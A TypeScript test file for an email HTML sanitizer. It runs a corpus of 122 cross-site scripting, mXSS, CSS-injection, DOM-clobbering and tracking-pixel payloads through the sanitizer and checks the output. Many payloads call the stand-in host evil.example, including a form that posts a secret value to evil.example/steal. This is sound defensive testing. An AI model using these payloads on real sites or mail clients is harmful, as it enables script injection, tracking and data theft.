// Card 24 round 2: the verifier's hostile corpus (runs/btd/reports/card24-25/verifier/corpus.ts, synthetic, copied as written) as
// sanitizer tests. Each output is parsed again and must hold only what a browser may build safely with scripting on or off.
import { describe, expect, test } from 'bun:test';
import { randomBytes } from 'node:crypto';
import { imagePath } from './imageProxy';
import { sanitizeHtml } from './sanitize';

const key = randomBytes(32);
const clean = (html: string) => sanitizeHtml(html, (u) => imagePath(key, u));
const P = '__pwn';
export const CORPUS: [string, string][] = [
  // script in many spellings
  ['script-plain', `<script>${P}('script-plain')</script>`],
  ['script-upper-src', `<SCRIPT SRC="https://evil.example/a.js"></SCRIPT>`],
  ['script-mixed-slash', `<ScRiPt/x>${P}('script-mixed-slash')</sCrIpT>`],
  ['script-split', `<scr<script>ipt>${P}('script-split')</scr</script>ipt>`],
  ['script-nested-text', `<div><script>/*</div>*/${P}('script-nested-text')</script></div>`],
  ['script-type-module', `<script type="module">${P}('script-module')</script>`],
  ['script-in-table', `<table><tr><td><script>${P}('script-in-table')</script></td></tr></table>`],
  // on* handlers
  ['onerror', `<img src=x onerror="${P}('onerror')">`],
  ['onerror-upper', `<IMG SRC=x ONERROR=${P}('onerror-upper')>`],
  ['onerror-slash', `<img/src=x/onerror=${P}('onerror-slash')>`],
  ['onerror-tab', `<img src=x onerror\t=${P}('onerror-tab')>`],
  ['body-onload', `<body onload="${P}('body-onload')"><p>hi</p></body>`],
  ['details-ontoggle', `<details open ontoggle="${P}('ontoggle')"><summary>x</summary></details>`],
  ['div-onmouseover', `<div onmouseover="${P}('mouseover')" style="width:500px;height:500px">hover</div>`],
  ['onfocus-autofocus', `<a href="https://ok.example/" autofocus onfocus="${P}('onfocus')">f</a>`],
  ['quote-break-single', `<p title='x" onmouseover="${P}(\\'quote-single\\')" y'>quote</p>`],
  ['quote-break-unquoted', `<p title=x"onmouseover=${P}('quote-unq')>q</p>`],
  ['attr-entity-quote', `<p title="&quot; onmouseover=&quot;${P}('ent-quote')">e</p>`],
  ['weird-attr-parse', `<img """><script>${P}('weird-attr')</script>">`],
  // javascript: and data: links, entity encoded
  ['js-link', `<a href="javascript:${P}('js-link')">a</a>`],
  ['js-link-case-space', `<a href="  JaVaScRiPt:${P}('js-case')">a</a>`],
  ['js-link-tab', `<a href="java\tscript:${P}('js-tab')">a</a>`],
  ['js-link-ent-tab', `<a href="java&#x09;script:${P}('js-ent-tab')">a</a>`],
  ['js-link-ent-dec', `<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;${P}('js-ent-dec')">a</a>`],
  ['js-link-ent-nosemi', `<a href="&#106&#97&#118&#97&#115&#99&#114&#105&#112&#116&#58${P}('js-ent-nosemi')">a</a>`],
  ['js-link-ent-hex-colon', `<a href="&#x6A;avascript&colon;${P}('js-ent-colon')">a</a>`],
  ['js-link-ent-newline', `<a href="jav&NewLine;ascript:${P}('js-newline')">a</a>`],
  ['js-link-zero-pad', `<a href="&#0000106avascript:${P}('js-pad')">a</a>`],
  ['vbscript-link', `<a href="vbscript:msgbox(1)">a</a>`],
  ['data-html-link', `<a href="data:text/html,<script>${P}('data-link')</script>">a</a>`],
  ['data-html-b64', `<a href="data:text/html;base64,PHNjcmlwdD5fX3B3bignZGF0YS1iNjQnKTwvc2NyaXB0Pg==">a</a>`],
  ['js-area', `<map name=m><area shape=rect coords=0,0,100,100 href="javascript:${P}('area')"></map>`],
  ['js-img-src', `<img src="javascript:${P}('img-js')">`],
  ['js-background', `<table background="javascript:${P}('bg-js')"><tr><td>x</td></tr></table>`],
  ['relative-link', `<a href="/api/v1/mail/sync">rel</a>`],
  // srcdoc and nested iframes, objects
  ['iframe-srcdoc', `<iframe srcdoc="<script>parent.${P}('srcdoc')</script>"></iframe>`],
  ['iframe-js', `<iframe src="javascript:parent.${P}('iframe-js')"></iframe>`],
  ['iframe-nested', `<iframe><iframe src="https://evil.example/inner"></iframe></iframe><p>after</p>`],
  ['iframe-remote', `<IFRAME SRC=https://evil.example/frame></IFRAME>`],
  ['frameset', `<frameset><frame src="https://evil.example/f"></frameset>`],
  ['object', `<object data="https://evil.example/o.swf"></object><embed src="https://evil.example/e.swf"><applet code=x></applet>`],
  ['portal', `<portal src="https://evil.example/p"></portal>`],
  // meta refresh, base, link
  ['meta-refresh', `<meta http-equiv="refresh" content="0;url=https://evil.example/refresh">`],
  ['meta-colorscheme-refresh', `<meta name="color-scheme" http-equiv="refresh" content="0;url=https://evil.example/cs">`],
  ['meta-colorscheme-ok', `<meta name="color-scheme" content="light dark">`],
  ['base-href', `<base href="https://evil.example/"><a href="x">rel</a><img src="rel.png">`],
  ['link-css', `<link rel="stylesheet" href="https://evil.example/s.css"><link rel="prefetch" href="https://evil.example/pf">`],
  // forms
  ['form-action', `<form action="https://evil.example/steal" method="post"><input name="p" value="secret"><button>Go</button></form>`],
  ['formaction', `<button formaction="https://evil.example/fa">b</button><input type="image" src="https://evil.example/i.png">`],
  ['isindex', `<isindex action="https://evil.example/isindex">`],
  // svg and math
  ['svg-script', `<svg><script>${P}('svg-script')</script></svg>`],
  ['svg-onload', `<svg onload="${P}('svg-onload')"><circle r=5></circle></svg>`],
  ['svg-animate', `<svg><animate onbegin="${P}('animate')" attributeName="x" dur="1s"></animate></svg>`],
  ['svg-xlink', `<svg><a xlink:href="javascript:${P}('xlink')"><text y="20">x</text></a></svg>`],
  ['svg-image', `<svg><image href="https://evil.example/svgimg.png"></image></svg>`],
  ['math-href', `<math><mi xlink:href="javascript:${P}('math')">x</mi></math>`],
  ['img-data-svg', `<img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload='${P}(1)'></svg>">`],
  // CSS
  ['css-url-js', `<div style="background:url(javascript:${P}('css-js'))">x</div>`],
  ['css-import-url', `<style>@import url(https://evil.example/a.css);</style>`],
  ['css-import-str', `<style>@import 'https://evil.example/b.css';</style>`],
  ['css-import-escape', `<style>@\\69mport url(//evil.example/c.css);</style>`],
  ['css-import-comment', `<style>@im/**/port url(//evil.example/d.css);</style>`],
  ['css-expression', `<div style="width:expression(${P}('expr'))">x</div>`],
  ['css-expression-escape', `<div style="width:expr\\65ssion(${P}('expr2'))">x</div>`],
  ['css-behavior', `<div style="behavior:url(https://evil.example/x.htc)">x</div>`],
  ['css-moz-binding', `<div style="-moz-binding:url(https://evil.example/x.xml#x)">x</div>`],
  ['css-remote-bg', `<div style="background-image:url('https://evil.example/bg.png');width:50px;height:50px">x</div>`],
  ['css-unclosed-url-attr', `<div style="width:60px;height:60px;background:url(https://evil.example/unclosed-attr.png">x</div>`],
  ['css-unclosed-url-style', `<style>.u{width:60px;height:60px;background:url(https://evil.example/unclosed-style.png</style><div class="u">x</div>`],
  ['css-image-set', `<div style="width:50px;height:50px;background-image:image-set('https://evil.example/is.png' 1x)">x</div>`],
  ['css-webkit-image-set', `<div style="width:50px;height:50px;background-image:-webkit-image-set(url(https://evil.example/wis.png) 1x)">x</div>`],
  ['css-font-face', `<style>@font-face{font-family:e;src:url(https://evil.example/f.woff)}p{font-family:e}</style><p>font</p>`],
  ['css-cursor-list', `<ul style="list-style:url(https://evil.example/li.png);cursor:url(https://evil.example/cur.png),auto"><li>x</li></ul>`],
  ['css-content-url', `<style>p::before{content:url(https://evil.example/content.png)}</style><p>c</p>`],
  ['css-border-image', `<div style="border:10px solid;border-image:url(https://evil.example/bi.png) 30">b</div>`],
  ['css-entity-url', `<div style="width:50px;height:50px;background-image:url(&quot;https://evil.example/ent.png&quot;)">x</div>`],
  ['css-escape-url', `<div style="width:50px;height:50px;background:u\\72l(https://evil.example/esc.png)">x</div>`],
  ['css-protocol-relative', `<div style="width:50px;height:50px;background:url(//evil.example/pr.png)">x</div>`],
  ['css-style-breakout', `<style>a{content:"</style><img src=x onerror=${P}('style-break')>"}</style>`],
  ['css-lt-in-style', `<style>a{color:red}<\/style><img src=x onerror=${P}('lt')></style>`],
  // position fixed overlays
  ['fixed-overlay', `<div style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:2147483647;background:red">OVERLAY</div>`],
  ['fixed-escape', `<div style="position:fi\\78 ed;top:0">e</div><div style="position:/**/fixed">c</div><div style="POSITION : FIXED">u</div>`],
  ['fixed-in-style', `<style>.o{position:fixed;inset:0;background:red}</style><div class="o">o</div>`],
  // mXSS: noscript, style, title, textarea, comments, foreign content
  ['noscript-title', `<noscript><p title="</noscript><img src=x onerror=${P}('noscript')>"></noscript>`],
  ['noscript-img', `<noscript><img src=x onerror=${P}('noscript-img')></noscript>`],
  ['noscript-style', `<noscript><style></noscript><img src=x onerror=${P}('noscript-style')></style></noscript>`],
  ['style-img', `<style><img src=x onerror=${P}('style-img')></style>`],
  ['title-img', `<title><img src=x onerror=${P}('title-img')></title>`],
  ['textarea-img', `<textarea><img src=x onerror=${P}('textarea')></textarea>`],
  ['xmp-noembed-noframes', `<xmp><img src=x onerror=${P}('xmp')></xmp><noembed><img src=x onerror=${P}('noembed')></noembed><noframes><img src=x onerror=${P}('noframes')></noframes>`],
  ['svg-style-img', `<svg><style><img src=x onerror=${P}('svg-style')></style></svg>`],
  ['math-mglyph', `<math><mtext><table><mglyph><style><img src=x onerror=${P}('mglyph')></style></mglyph></table></mtext></math>`],
  ['form-math', `<form><math><mtext></form><form><mglyph><style></math><img src onerror=${P}('form-math')>`],
  ['svg-foreign-close', `<svg></p><style><a id="</style><img src=1 onerror=${P}('svg-p')>">`],
  ['comment-gt', `<!--><img src=x onerror=${P}('comment-gt')>-->`],
  ['comment-bang', `<!-- --!><img src=x onerror=${P}('comment-bang')> -->`],
  ['comment-attr', `<!--<img src="--><img src=x onerror=${P}('comment-attr')//">`],
  ['cdata', `<![CDATA[><img src=x onerror=${P}('cdata')>]]>`],
  ['pi', `<?xml ><img src=x onerror=${P}('pi')>?>`],
  ['template', `<template><img src=x onerror=${P}('template')></template>`],
  ['select-style', `<select><style><img src=x onerror=${P}('select')></style></select>`],
  ['plaintext', `<plaintext><img src=x onerror=${P}('plaintext')>`],
  // images, trackers, srcset
  ['tracker-1x1', `<img src="https://evil.example/t1.gif" width="1" height="1">`],
  ['tracker-style', `<img src="https://evil.example/t2.gif" style="width:1px;height:1px">`],
  ['tracker-0', `<img src="https://evil.example/t3.gif" width="0" height="0">`],
  ['srcset', `<img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" srcset="https://evil.example/ss.png 1x" width=20 height=20>`],
  ['picture-source', `<picture><source srcset="https://evil.example/ps.png"><img src="https://ok.example/p.png" width=20 height=20></picture>`],
  ['video-poster', `<video poster="https://evil.example/poster.png"></video><audio src="https://evil.example/a.mp3"></audio>`],
  ['body-background', `<body background="https://ok.example/bodybg.png"><p>b</p></body>`],
  ['cid', `<img src="cid:part1@example" alt="cid image" width="40" height="30">`],
  ['img-metadata', `<img src="http://169.254.169.254/latest/meta-data/" width=20 height=20><img src="http://10.0.0.7/x.png" width=20 height=20>`],
  ['a-ping', `<a href="https://ok.example/" ping="https://evil.example/ping" target="_top" rel="opener">ping</a>`],
  ['mailto-tel', `<a href="mailto:a@example.com">m</a> <a href="tel:+15550100">t</a>`],
  // DOM clobbering of the frame document the page script walks
  ['clobber', `<img name="defaultView" src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" width=20 height=20>`
    + `<img name="body" width=20 height=20><img name="addEventListener" width=20 height=20><img name="documentElement" width=20 height=20><p>clobber text</p>`],
  // noscript wrapper around everything the first wall should remove (verifier follow up)
  ['noscript-meta-refresh', `<noscript><meta http-equiv="refresh" content="0;url=https://evil.example/noscript-refresh"></noscript><p>ns refresh</p>`],
  ['noscript-remote-img', `<noscript><img src="https://evil.example/noscript-img.png" width=40 height=40></noscript>`],
  ['noscript-iframe', `<noscript><iframe src="https://evil.example/noscript-frame"></iframe></noscript>`],
  ['noscript-form', `<noscript><form action="https://evil.example/noscript-form"><input name=q value=x><button id=nsb>Go</button></form></noscript>`],
  ['noscript-link-top', `<noscript><a id=nstop href="https://evil.example/noscript-top" target="_top">top</a></noscript>`],
  ['noscript-script', `<noscript><script>${P}('noscript-script')</script></noscript>`],
  ['noscript-link-css', `<noscript><link rel=stylesheet href="https://evil.example/noscript.css"></noscript>`],
  ['noscript-base', `<noscript><base href="https://evil.example/"></noscript><a href="https://ok.example/">ok</a>`],
];

/** Tags a browser could build from the output that must never appear, and raw text containers that hide markup from the sanitizer. */
const BAD_TAGS = ['script', 'iframe', 'frame', 'frameset', 'object', 'embed', 'applet', 'form', 'input', 'button', 'textarea', 'select', 'option', 'base', 'link', 'svg',
  'math', 'portal', 'template', 'video', 'audio', 'source', 'noscript', 'noembed', 'noframes', 'xmp', 'plaintext', 'title', 'isindex', 'image', 'animate', 'mglyph'];
const SAFE_URL = /^(\/api\/v1\/mail\/image\?s=[\w-]+&u=[\w%.~-]+|data:image\/(png|gif|jpeg|webp)[;,])/;

/** Problems in sanitized HTML, from a second parse plus a raw scan for start tags (so a container parsed as text still counts; a stray end tag is ignored by browsers). */
function problems(out: string) {
  const bad: string[] = [];
  const raw = out.match(new RegExp(`<(${BAD_TAGS.join('|')})(?=[\\s/>]|$)`, 'gi'));
  if (raw) bad.push(...raw.map((t) => 'raw ' + t));
  let css = '';
  new HTMLRewriter().on('*', { element(e) {
    const tag = e.tagName.toLowerCase();
    if (BAD_TAGS.includes(tag)) bad.push('tag ' + tag);
    if (tag === 'meta' && (e.getAttribute('name') !== 'color-scheme' || e.hasAttribute('http-equiv'))) bad.push('meta');
    for (const [name, value] of e.attributes as Iterable<[string, string]>) {
      if (/^on/i.test(name) || ['srcset', 'formaction', 'action', 'ping', 'poster', 'srcdoc', 'xlink:href', 'name', 'form', 'autofocus'].includes(name) && !(tag === 'meta' && name === 'name')) bad.push(`${tag}[${name}]`);
      if ((name === 'src' || name === 'background') && !SAFE_URL.test(value)) bad.push(`${tag}[${name}=${value}]`);
      if (name === 'href' && (tag !== 'a' || !/^(https?:|mailto:|tel:)/i.test(value))) bad.push(`${tag}[href=${value}]`);
      if (name === 'style') css += '\n' + value;
    }
    if (tag === 'a' && e.hasAttribute('href') && (e.getAttribute('target') !== '_blank' || e.getAttribute('rel') !== 'noopener noreferrer')) bad.push('a target/rel');
  } }).on('style', { text(t) { css += t.text; } }).transform(out);
  if (/@import|expression\s*\(|javascript:|vbscript:|behaviou?r|binding|<|position\s*:\s*fixed/i.test(css)) bad.push('css ' + css.match(/@import|expression\s*\(|javascript:|vbscript:|behaviou?r|binding|<|position\s*:\s*fixed/i)![0]);
  for (const m of css.matchAll(/url\(\s*(['"]?)([^'")]*)/gi)) if (!SAFE_URL.test(m[2]!) || m[1] !== "'") bad.push('css url ' + m[2]);
  // Off server hosts may only appear inside a proxy path (the proxy refuses private ones when fetched).
  if (out.replace(/\/api\/v1\/mail\/image\?s=[\w-]+&u=[\w%.~-]+/g, '').includes('evil.example')) bad.push('evil.example outside the proxy');
  return bad;
}

describe('the verifier corpus', () => {
  test('has all 122 cases', () => expect(CORPUS.length).toBe(122));
  for (const [name, raw] of CORPUS) test(name, () => expect(problems(clean(raw))).toEqual([]));

  test('raw text containers go with everything inside, and the mail around them stays', () => {
    expect(clean('<p>a</p><noscript><img src=x onerror=x()><p>hidden</p></noscript><p>b</p>')).toBe('<p>a</p><p>b</p>');
    for (const tag of ['noscript', 'noembed', 'noframes', 'xmp', 'iframe', 'template', 'title', 'textarea', 'select']) expect(clean(`<${tag}><p>in</p></${tag}><p>out</p>`), tag).toBe('<p>out</p>');
    expect(clean('<p>before</p><plaintext><p>rest</p>')).toBe('<p>before</p>');
    expect(clean('<noscript><meta http-equiv="refresh" content="0;url=https://evil.example/r"></noscript><p>ns refresh</p>')).toBe('<p>ns refresh</p>');
  });

  test('name and form attributes are dropped, so mail cannot clobber the frame document', () => {
    expect(clean('<img name="body" width=20 height=20><p name="defaultView" form="f" id="x">t</p>')).toBe('<img width="20" height="20"><p id="x">t</p>');
  });

  test('an unclosed url() in an attribute or a style element still goes through the proxy', () => {
    for (const html of ['<div style="background:url(https://evil.example/u.png">x</div>', '<style>.u{background:url(https://evil.example/u.png</style><div class="u">x</div>']) {
      const out = clean(html);
      expect(out).toContain("url('/api/v1/mail/image?s=");
      expect(problems(out)).toEqual([]);
    }
  });
});
